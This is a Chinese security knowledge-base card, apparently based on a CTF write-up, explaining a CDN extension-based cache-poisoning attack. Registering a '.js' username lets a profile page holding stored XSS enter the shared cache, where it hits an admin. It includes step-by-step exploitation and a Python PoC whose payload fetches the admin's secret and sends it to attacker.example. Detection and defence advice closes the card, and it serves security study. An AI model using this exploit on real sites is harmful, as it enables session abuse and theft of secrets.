---
id: web-generic-cache-poisoning-username-extension-static-cache-stored-xss
title: 'CDN 按 URL 扩展名判定静态资源：注册 .js 后缀用户名让动态个人主页进入共享缓存，Vary: Cookie 未生效，带存储型 XSS 的页面被缓存后投毒管理员'
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: username-extension-static-cache-stored-xss-vary-cookie
tags:
- web
- cache-poisoning
- cdn
- stored-xss
- cloudflare
- extension-cache
- admin-bot
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T04:36:43+08:00'
  notes: '已对照原文全文与图片核对：响应头 Vary: Accept-Encoding / Vary: Cookie / Content-Type: text/html; charset=utf-8 / Server: cloudflare / CF-RAY（图13），两浏览器不同 Cookie 命中同一 /profile/Smi1e.js 缓存（图14-15），Cloudflare 按静态扩展名缓存、注册 .js 后缀用户名、首次GET前POST投毒、同地区VPS、fetch(''/profile'') 正则提 secret 外带均与原文及公开 exp 一致；原文未确认 Vary 失效原因，卡片已按现象表述。未执行 PoC。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-username-extension-static-cache-stored-xss/
draft: false
kb_aliases:
- .js 用户名缓存投毒
- 扩展名缓存投毒
- CDN 静态扩展名缓存动态页
- Cloudflare 扩展名缓存投毒
- 用户名后缀缓存投毒
- Vary Cookie 缓存未生效
- 公共缓存 XSS 投毒
---

## 一句话结论

当 CDN/缓存层按 URL 扩展名判定是否缓存（Cloudflare 默认只缓存 `.js`/`.css`/图片等静态扩展名），而应用允许用户注册形如 `xxx.js` 的用户名、使动态个人主页 URL（`/profile/xxx.js`）以 `.js` 结尾时，动态 HTML 响应会被写入共享缓存；尽管响应带 `Vary: Cookie`，不同 Cookie 的请求仍命中同一缓存。攻击者先在资料里存好 XSS（未加引号属性注入）、在首次 GET 前完成写入并自己 GET 一次预热缓存，管理员访问该 URL 即命中带 XSS 的缓存页，在管理员会话里执行脚本，fetch 同源 `/profile` 取出 secret 外带。

## 原理

- **按扩展名的静态缓存规则**：Cloudflare 等 CDN 默认只对 JS、CSS、图片、音频、文档等静态扩展名资源做缓存，PHP/HTML 动态页面默认不缓存。缓存键只按 URL 计算；只要 URL 以 `.js` 结尾（用户名 `Smi1e.js` → `/profile/Smi1e.js`），这条本应动态生成 HTML 的响应就被当作静态资源缓存下来。
- **用户名可控路径后缀**：注册接口允许任意用户名，于是攻击者能决定路径最后一段的扩展名，把"动态页"伪装成"静态 JS 文件"。
- **Vary: Cookie 未生效**：原文抓包显示该响应同时带 `Vary: Accept-Encoding` 与 `Vary: Cookie`（`Content-Type: text/html; charset=utf-8`，`Server: cloudflare`，`CF-RAY`）。但本地用两个浏览器、两个账号（Cookie 不同）访问同一 URL，命中了同一份缓存（头像还是首次访问时的旧图，之后上传的头像不变），说明该 CDN 对这种按扩展名缓存的响应并未按 `Vary: Cookie` 区分缓存。原文与同行讨论认为 `Vary` 头可能没起作用（静态缓存被当公共文件），具体原因原文未确认，按现象利用即可。
- **首次 GET 决定缓存内容**：第一次 GET 时响应进入缓存，过期前内容不会变。所以必须在首次访问前把 XSS payload 写进资料；若先访问后修改，缓存里还是旧内容（只能等缓存过期重新投毒或爆破过期时间）。
- **投毒需同一 CDN 节点**：缓存是分布式的，攻击者预热命中的边缘节点不一定是管理员访问的节点；原文的做法是购买与管理员同地区/同节点的 VPS 来保证命中同一缓存服务器。
- **投毒后的执行**：管理员访问 `/profile/<user>.js` 拿到缓存里的个人页 HTML，其中 `shoesize` 字段把 payload 输出到未加引号属性（`<select ... value=1 tabindex=1 contenteditable autofocus onfocus='...'>`），加载即触发 XSS；脚本以管理员身份 `fetch('/profile')` 读自己的资料页，正则取 secret 后用 `new Image().src` 外带。

## 触发条件

- CDN/缓存按 URL 扩展名判定是否缓存，且攻击者可控制路径末段使其以可缓存扩展名结尾（用户名、slug、文件名等）。
- 该 URL 返回动态 HTML，且页面包含用户可控/可存储的 XSS sink（如未加引号属性值注入）。
- 缓存跨用户共享（`Vary: Cookie` 未生效或被忽略），响应未设为私有/不缓存。
- 存在让管理员/机器人访问给定 URL 的入口。
- （原文做法）投毒请求与管理员访问需命中同一 CDN 缓存节点。

## 利用步骤

1. 观察响应头识别缓存层与规则：`Server: cloudflare`、`CF-RAY`、`Vary: Cookie`，对比 `.js` 结尾 URL 与普通 URL 的缓存行为。
2. 找到可注册 `.js` 后缀用户名的注册点，注册 `hfs-<随机数>.js` 并登录。
3. **在首次 GET 前** 直接 POST 修改资料，把 XSS payload 写进未加引号的 shoesize 字段：`1 tabindex=1 contenteditable autofocus onfocus='<JS>'`。
4. 用同一会话 GET `/profile/<user>.js`，让 CDN 缓存带 XSS 的页面（投毒）。
5. 用另一浏览器/另一账号（不同 Cookie）访问同一 URL 验证命中缓存，确认跨 Cookie 共享。
6. 选择与管理员同地区节点（原文：购买指定地区 VPS）保证命中同一缓存服务器，把 URL 提交给管理员访问入口。
7. 管理员浏览器加载缓存页触发 XSS：`fetch('/profile')` 读管理员自己的资料页，正则 `/secret(.*)>/` 提取 secret，`new Image().src` 外带到攻击者服务器。
8. 若错过时机（首次 GET 之后才改资料），只能等缓存过期重投或对过期时间做爆破。

## PoC

```python
import requests, random

payload = '''fetch("/profile").then(function(e){e.text().then(function(f){new Image().src='//attacker.example/?'+/secret(.*)>/.exec(f)[0]})})'''
s = requests.Session()
base = 'http://target'
s.get(base + '/login')

username = 'hfs-' + str(random.randint(1000000, 99999999)) + '.js'
password = username

# 注册 .js 后缀用户名
s.post(base + '/login', data='login=%s&password=%s' % (username, password),
       headers={'Content-Type': 'application/x-www-form-urlencoded'})

# 首次 GET 之前 POST 资料：shoesize 未加引号属性注入（multipart）
raw = ('--B\r\nContent-Disposition: form-data; name="firstname"\r\n\r\nazz\r\n'
       '--B\r\nContent-Disposition: form-data; name="lastname"\r\n\r\nzzz\r\n'
       '--B\r\nContent-Disposition: form-data; name="shoesize"\r\n\r\n'
       "1 tabindex=1 contenteditable autofocus onfocus='" + payload + "'\r\n"
       '--B--\r\n')
s.post(base + '/profile/' + username, data=raw.encode(),
       headers={'Content-Type': 'multipart/form-data; boundary=B'})

# 预热缓存（投毒）
s.get(base + '/profile/' + username)
print('poisoned. go report ' + base + '/profile/' + username)
```

## 变体与关联

- 变体：其他静态扩展名（`.css`/`.jpg`/`.ico`/`.png`）同样能触发；路径后缀来源可以是用户名、文件名、slug、标签等；缓存过期后可重新投毒或计算过期时间爆破。
- 关联：[[web-generic-xss-unquoted-attribute-value-space-breakout-autofocus-onfocus]]（本链的 XSS sink）、[[web-generic-cache-poisoning-web-cache-deception-url-normalization-mismatch]]（CDN 静态判定与源站归一化错位）、[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]（未键 Cookie 的缓存投毒同类）。
- 边界：缓存遵守 `Vary: Cookie`/缓存键含 Cookie、按 Content-Type 判定不缓存该 URL、或用户名不允许 `.` 等扩展名结尾时，跨用户投毒不成立。

## 检测与防御

- 缓存配置：不要只按 URL 后缀判定可缓存；含用户内容的动态页显式 `Cache-Control: private, no-store`；尊重 `Vary: Cookie`（缓存键包含 Cookie 或不做共享缓存）；对 `/profile/*.js` 这类路径强制按动态页处理。
- 应用侧：限制或规范化用户名（禁止以静态资源扩展名结尾）；资料字段做 HTML 转义与类型白名单，修掉未加引号属性注入 sink。
- 检测：同一 URL 被不同 Cookie 命中缓存的访问日志、注册表中 `.js` 后缀账号、缓存响应里出现 `autofocus`/`onfocus=` 等属性注入特征、管理员会话发起的异常 `/profile` 读取与外带请求。
